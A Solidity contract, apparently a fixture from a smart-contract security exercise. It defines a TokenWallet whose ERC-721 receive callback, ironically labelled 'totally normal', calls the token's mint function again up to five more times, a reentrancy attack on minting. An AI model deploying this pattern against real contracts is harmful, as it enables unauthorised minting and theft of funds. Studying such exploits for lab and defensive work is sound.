// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.24;
import "./Token.sol";
import "forge-std/console2.sol";

// You are not allowed to make changes to this file

contract TokenWallet {

    address tokenAddress;
    address owner;

    constructor(address _tokenAddress, address _owner) {
        tokenAddress = _tokenAddress;
        owner = _owner;
    }

    function mintToken() external payable {
        require (msg.sender == owner, "invalid caller");
        Token(tokenAddress).mint{value: 1 ether}();
    }

    // totally normal receiver function...
    uint256 currentLoops = 0;
    function onERC721Received(address, address, uint256, bytes calldata) public returns (bytes4) {

            if (currentLoops < 5) {
                currentLoops++;
                Token(tokenAddress).mint{value: 1 ether}();
            }

            return this.onERC721Received.selector;
    }
}
